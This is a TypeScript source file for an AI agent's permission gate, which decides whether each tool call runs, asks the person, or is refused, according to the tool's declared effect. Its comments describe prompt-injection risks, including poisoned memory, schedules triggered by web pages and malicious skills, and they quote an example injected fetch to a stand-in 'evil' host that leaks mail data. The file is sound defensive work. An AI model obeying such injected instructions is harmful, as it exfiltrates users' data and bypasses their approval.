// The one gate every tool call passes: it judges what the action does, from the effect its tool declares, and
// decides to run it, ask the person, or refuse. One rule set, a deny always winning, no second permission
// system (docs/port/asks-first.md). Pure logic: no files, no network, every rule a unit test.

import type { WordsFrom } from "../models/index.ts";

/** What a tool does to the world. A closed list: a tool that fits none of these can't be declared. */
export type Effect =
  /** Reads files, the web, mail; or changes only hubnx Agent's own folder, where nothing is lost. */
  | "reads"
  /**
   * Changes what hubnx Agent remembers: words a later conversation treats as the person's own. After outside
   * content, an injected line saved here would come back as the person's instruction in a conversation that
   * looks clean (the memory review, 2026-11-13), so then it asks.
   */
  | "remembers"
  /** Sends something to a person or a service: a message, an email, a form. */
  | "sends"
  /**
   * Sets up work that runs later, unwatched: a schedule. Always asked, as the one sentence the person approves,
   * and never a standing yes (docs/port/schedules.md).
   */
  | "schedules"
  /**
   * Starts, now, work the person set up (a schedule). The run acts on the person's standing yeses in a
   * conversation of its own, so after outside content a page could start it again and again: then it asks,
   * as a save to memory does (the schedules review, 2026-11-13).
   */
  | "runs_schedules"
  /**
   * Installs instructions hubnx Agent will follow later: a skill. Always asked, its whole text on the card, and
   * never a standing yes (ClawHub's 341 malicious skills were installed with a click: docs/port/tools.md › 6).
   */
  | "installs"
  | "posts_publicly"
  | "deletes"
  | "spends"
  /**
   * Opens an address that came from an email, a file or a forwarded message, never from the person: always asked, never
   * "always", since an injected "fetch https://evil/collect?d=<data>" is how mail leaks (EchoLeak, ShadowLeak: v1-step5.md › decision 2). A tool
   * doesn't declare it; its `asksWhen` returns it for one call.
   */
  | "opens"
  /** A password, a card, a money transfer, a sign-in: the person does these themselves, never the agent. */
  | "needs_the_person";

/** How one call looks to the person, built from its input by the tool that knows what the input means. */
export type ActionDescription = {
  /** The action, its verb and object only (the card's title): "Send an email to ann@example.com". */
  readonly summary: string;
  /** What it acts on, for the receipt's past-tense line: "an email to ann@example.com", "the schedule “Water”". */
  readonly object?: string;
  /**
   * What the receipt and the settled card say it did, or didn't: "Changed", "Not changed". An effect that asks has
   * its own words (the gate's verbs); a tool that changes things without asking gives its own (it would say "Done").
   */
  readonly done?: string;
  readonly notDone?: string;
  /** Facts the card shows in its facts row, in fixed words: "No cost: it doesn't use the AI". */
  readonly facts?: readonly string[];
  /** The exact text that would go out, when there is some. */
  readonly content?: string;
  /** A line between the title and the content, as a mail app shows an email's subject (v1-step5.md › decision 5). */
  readonly lead?: string;
  /** Who or where it goes: the stable id a grant is scoped to (an address, a chat id), never a display name. */
  readonly recipient?: string;
  readonly costUsd?: number;
  readonly undoable: boolean;
};

/** What the conversation shows, for a tool whose judgment depends on it. */
export type DescribeContext = {
  /** Web addresses that appeared in the person's messages or in what tools brought in: never ones only the model wrote. */
  readonly addressesSeen: ReadonlySet<string>;
  /** The call this description is for: a tool that checks at run time what its card showed keys it by this. */
  readonly callId: string;
  /** Where an address or link the person never gave came from, and each message read (v1-step5.md › decision 2). */
  readonly provenance?: Provenance;
};

/** One message a mail tool showed, as its headers say: never read back from the tool's words (step 5's review, E3, E4). */
export type MailMessageSeen = { readonly sender: string; readonly messageId: string | null; readonly subject: string; readonly addresses: readonly string[]; readonly links: readonly string[] };

/** What a mail tool's result showed, kept in the log with it, so who sent what outlives a compaction (S6). */
export type MailSeen = { readonly messages: readonly MailMessageSeen[] };

/**
 * Where words the person didn't write came from: an email (`named` is who sent it), a file or a forwarded message
 * (`named` is how a card names it, "the file “report.pdf”"). A file's links are treated as an email's are (0.3 review, finding 2).
 */
export type Origin = { readonly kind: "email" | WordsFrom["kind"]; readonly named: string };

/** What a card calls the kind of place: "an email", "a file", "a forwarded message". */
export const originKindWords: Readonly<Record<Origin["kind"], string>> = { email: "an email", file: "a file", "forwarded message": "a forwarded message" };

/** Where a send's warning says an address or link came from: "an email", or the file or message by name. */
export const originWords = (origin: Origin): string => (origin.kind === "email" ? originKindWords.email : origin.named);

/** The guard's lookups of what an email, a file or a forwarded message showed and the person never gave. */
export type Provenance = {
  /** An email address only outside words showed: where it came from. */
  readonly addressOrigin: (address: string) => Origin | null;
  /** A link only outside words showed, or that link with something added after its path (S4): where it came from. */
  readonly linkOrigin: (url: string) => Origin | null;
  /** A message read, by its Message-ID: who sent it, and its subject. */
  readonly message: (messageId: string) => { readonly sender: string; readonly subject: string } | null;
};

export type ToolSafety = {
  readonly effect: Effect;
  /** Throwing refuses the call, with the error's words as the reason the model reads. */
  readonly describe: (input: unknown, context: DescribeContext) => ActionDescription;
  /** Calls one turn may make at most: a page listing its own addresses can't lead the model on for ever. */
  readonly perTurnLimit?: number;
  /** A tool that brings outside content into the conversation (a web page, an email, someone else's message), and how to name it. */
  readonly bringsOutsideContent?: (input: unknown) => string;
  /**
   * The address of the page a call opens, as the tool reads it from its input. The web addresses in its output then count as
   * shown by that page, and come from wherever its own address came (an email, say). Never on a tool whose output can repeat
   * the model's own words: a file it wrote, a command's output, an error quoting its input all let a made-up address pass
   * as seen (the tools review, 2026-11-13).
   */
  readonly opensPage?: (input: unknown) => string;
  /**
   * Its output is the person's email: its result's `mail` facts say who sent each message, from its own headers, and name
   * every address and link shown of it. Only the links named there count as shown, since its output can also quote the
   * model's own words, and each opens on a card, unless the person wrote it too.
   */
  readonly mailContent?: true;
  /**
   * The input field the person may edit on the card ("text"), the edited text then being what runs; and the input that
   * saves the step as a draft instead of doing it (v1-screens.md › Step 5). Only a send card offers them.
   */
  readonly editable?: string;
  readonly draftInput?: (input: unknown) => unknown;
  /** What several of its calls are called on one card for a batch: "emails" ("Send 3 emails"). */
  readonly batchNoun?: string;
  /** One call that asks though the tool's effect wouldn't (a link from an email: `opens`); null for the usual rule. */
  readonly asksWhen?: (input: unknown, context: DescribeContext) => ActionDescription | null;
  /**
   * True when this call only looks (reads a file or a page, searches, lists) and changes nothing anywhere: it's left
   * off the turn's receipt, which lists what hubnx Agent did (agent/receipt.ts). Absent means it's listed.
   */
  readonly onlyLooks?: (input: unknown) => boolean;
};

/** A standing yes, kept as structured data: one effect, one tool, one recipient. Never raw text. */
export type Grant = { readonly effect: "sends"; readonly tool: string; readonly recipient: string };

export type ApprovalCard = {
  readonly tool: string;
  readonly summary: string;
  readonly content: string | null;
  readonly lead?: string | null;
  readonly recipient: string | null;
  readonly costUsd: number | null;
  readonly undoable: boolean;
  /** What outside content this conversation read before the request, so the person can see an injection coming. */
  readonly cameAfter: string | null;
  /** The buttons, named for the action. */
  readonly yes: string;
  readonly no: string;
  /** What the settled card says it did, or didn't: "Sent", "Not sent". */
  readonly done: string;
  readonly notDone: string;
  /** What it acts on ("the schedule “Water”"), and the tool's own facts for the facts row. */
  readonly object: string;
  readonly facts: readonly string[];
  /** Offered only for sending to one recipient, and never after outside content was read. */
  readonly offerAlways: string | null;
};

/** `invalid`: refused because the tool couldn't make sense of the request (the AI's own slip, never the person's rule). */
export type GateDecision = { readonly kind: "run" } | { readonly kind: "ask"; readonly card: ApprovalCard } | { readonly kind: "refuse"; readonly reason: string; readonly invalid?: true };

export function decide(
  call: { readonly name: string; readonly input: unknown },
  safety: ToolSafety | undefined,
  given: { readonly grants: readonly Grant[]; readonly cameAfter: string | null; readonly addressesSeen?: ReadonlySet<string>; readonly provenance?: Provenance; readonly callId?: string },
): GateDecision {
  // An empty source name is still outside content, never "none".
  const context = { grants: given.grants, cameAfter: given.cameAfter === null ? null : given.cameAfter.trim() || "outside content" };
  // A tool that declares nothing is asked about, never trusted: unknown means no.
  if (!safety) return { kind: "ask", card: card(call.name, { summary: `Use the tool ${call.name}`, content: JSON.stringify(call.input), undoable: false }, "sends", context.cameAfter, null) };
  let description: ActionDescription;
  try {
    description = safety.describe(call.input, { addressesSeen: given.addressesSeen ?? new Set(), ...(given.provenance ? { provenance: given.provenance } : {}), callId: given.callId ?? "" });
  } catch (error) {
    // An input the tool can't even describe is one the person couldn't judge. The tool's own reason, when it
    // gives one, lets the model correct the request.
    const why = error instanceof Error && error.message ? ` (${error.message.replace(/\.$/, "")})` : "";
    // The tool's own reason, said once ("Not run: <reason>"); without one, that it couldn't be judged.
    return { kind: "refuse", reason: why ? why.slice(2, -1) : `${call.name} couldn't describe this request, so the person couldn't judge it`, invalid: true };
  }
  // A link from an email, a file or a forwarded message: asked whatever the tool's effect, and never "always" (decision 2).
  const asked = safety.asksWhen?.(call.input, { addressesSeen: given.addressesSeen ?? new Set(), ...(given.provenance ? { provenance: given.provenance } : {}), callId: given.callId ?? "" });
  if (asked) return { kind: "ask", card: card(call.name, asked, "opens", context.cameAfter ?? "outside content", null) };
  switch (safety.effect) {
    case "reads":
      return { kind: "run" };
    case "remembers":
    case "runs_schedules":
      if (context.cameAfter === null) return { kind: "run" };
      return { kind: "ask", card: card(call.name, description, safety.effect, context.cameAfter, null) };
    case "needs_the_person":
      return { kind: "refuse", reason: `${description.summary}: this needs you. hubnx Agent never handles passwords, cards, money transfers or sign-ins; do this step yourself, then tell hubnx Agent to carry on.` };
    case "sends": {
      // An empty recipient is no recipient: an "always" for it would cover every call to the tool.
      // One address only: several (To, Cc, Bcc joined) would lose which is which (step 5's review, S7).
      const recipient = description.recipient?.trim() && !description.recipient.includes(",") ? description.recipient : null;
      const granted = recipient !== null && context.grants.some((grant) => grant.effect === "sends" && grant.tool === call.name && grant.recipient === recipient);
      // A standing yes fixes the recipient, not the content: after outside content, an injection could choose
      // what goes to a trusted address, so the person is asked again (step 3's review, 2026-11-13).
      if (granted && context.cameAfter === null) return { kind: "run" };
      return { kind: "ask", card: card(call.name, description, safety.effect, context.cameAfter, recipient !== null && context.cameAfter === null ? recipient : null) };
    }
    case "schedules":
    case "installs":
    case "posts_publicly":
    case "deletes":
    case "spends":
      return { kind: "ask", card: card(call.name, description, safety.effect, context.cameAfter, null) };
    default:
      return { kind: "ask", card: card(call.name, description, "sends", context.cameAfter, null) };
  }
}

/**
 * Each effect's words, fixed, never the model's (docs/decisions/v1-screens.md › Step 1): the two buttons, a matching
 * pair with no default, then what the card says once settled ("Sent to Ann · 9:16", "Not sent · you said no").
 */
const verbs: Readonly<Record<Exclude<Effect, "reads" | "needs_the_person">, { readonly yes: string; readonly no: string; readonly done: string; readonly notDone: string; readonly couldNot: string }>> = {
  remembers: { yes: "Save", no: "Don't save", done: "Saved", notDone: "Not saved", couldNot: "Couldn't save it" },
  sends: { yes: "Send", no: "Don't send", done: "Sent", notDone: "Not sent", couldNot: "Couldn't send it" },
  schedules: { yes: "Set it up", no: "Don't set it up", done: "Set up", notDone: "Not set up", couldNot: "Couldn't set up the schedule" },
  runs_schedules: { yes: "Run it now", no: "Don't run it", done: "Ran", notDone: "Not run", couldNot: "Couldn't run the schedule" },
  installs: { yes: "Install", no: "Don't install", done: "Installed", notDone: "Not installed", couldNot: "Couldn't install it" },
  posts_publicly: { yes: "Post", no: "Don't post", done: "Posted", notDone: "Not posted", couldNot: "Couldn't post it" },
  deletes: { yes: "Delete for good", no: "Keep", done: "Deleted", notDone: "Kept", couldNot: "Couldn't delete it" },
  spends: { yes: "Pay", no: "Don't pay", done: "Paid", notDone: "Not paid", couldNot: "Couldn't pay" },
  opens: { yes: "Open", no: "Don't open", done: "Opened", notDone: "Not opened", couldNot: "Couldn't open it" },
};

/** What a receipt says when the AI never managed a request the tool could make sense of: "Couldn't set up the schedule". */
export function couldNotWords(effect: Effect): string {
  return effect === "reads" || effect === "needs_the_person" ? "Couldn't do it" : verbs[effect].couldNot;
}

/** What a settled card or a receipt says came of a call: the tool's own words, else its effect's. */
export function pastWords(effect: Effect, description: Pick<ActionDescription, "done" | "notDone">): { readonly done: string; readonly notDone: string } {
  const verb = effect === "reads" || effect === "needs_the_person" ? null : verbs[effect];
  return { done: description.done ?? verb?.done ?? "Done", notDone: description.notDone ?? verb?.notDone ?? "Not done" };
}

function card(tool: string, description: ActionDescription, effect: keyof typeof verbs, cameAfter: string | null, alwaysFor: string | null): ApprovalCard {
  const { yes, no } = verbs[effect];
  const { done, notDone } = pastWords(effect, description);
  return {
    tool,
    summary: description.summary,
    content: description.content ?? null,
    lead: description.lead ?? null,
    recipient: description.recipient ?? null,
    costUsd: description.costUsd ?? null,
    undoable: description.undoable,
    cameAfter,
    yes: effect === "spends" && description.costUsd !== undefined ? `Pay $${description.costUsd.toFixed(2)}` : yes,
    no,
    done,
    notDone,
    object: description.object ?? description.summary,
    facts: description.facts ?? [],
    offerAlways: alwaysFor === null ? null : `Always send to ${alwaysFor}`,
  };
}
